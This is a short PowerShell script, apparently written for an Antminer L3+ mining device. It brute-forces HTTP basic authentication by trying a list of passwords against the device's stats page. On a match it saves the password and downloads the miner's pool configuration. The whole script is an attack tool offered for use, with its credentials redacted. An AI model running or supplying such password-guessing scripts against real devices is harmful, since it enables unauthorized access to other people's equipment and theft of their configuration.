# Smart Brute Force & Ident for L3+
$ip = "192.0.2.61"
$user = "<REDACTED_SECRET>"
$passwords = @(
    "<REDACTED_SECRET>"
)

foreach ($pw in $passwords) {
    $pair = "${user}:${pw}"
    $base64 = [Convert]::ToBase64String([System.Text.Encoding]::ASCII.GetBytes($pair))
    try {
        # We try the stats page which is usually open or requires basic auth
        $r = Invoke-WebRequest -Uri "http://$ip/cgi-bin/stats.cgi" -Headers @{ Authorization = "<REDACTED_SECRET>" } -TimeoutSec 2 -ErrorAction Stop
        Write-Host "MATCH FOUND: $user / '$pw'" -ForegroundColor Green
        $pw | Out-File "L3_Project\found_password.txt"

        # Save pool config immediately while we have access
        try {
            $conf = Invoke-WebRequest -Uri "http://$ip/cgi-bin/get_miner_conf.cgi" -Headers @{ Authorization = "<REDACTED_SECRET>" } -TimeoutSec 5
            $conf.Content | Out-File "L3_Project\pool_config_backup.json"
            Write-Host "Pool config backed up successfully." -ForegroundColor Cyan
        } catch {
            Write-Host "Could not fetch config file via web, will try stats parsing..." -ForegroundColor Yellow
            $r.Content | Out-File "L3_Project\stats_dump.html"
        }
        break
    } catch {
        # Continue to next password
    }
}
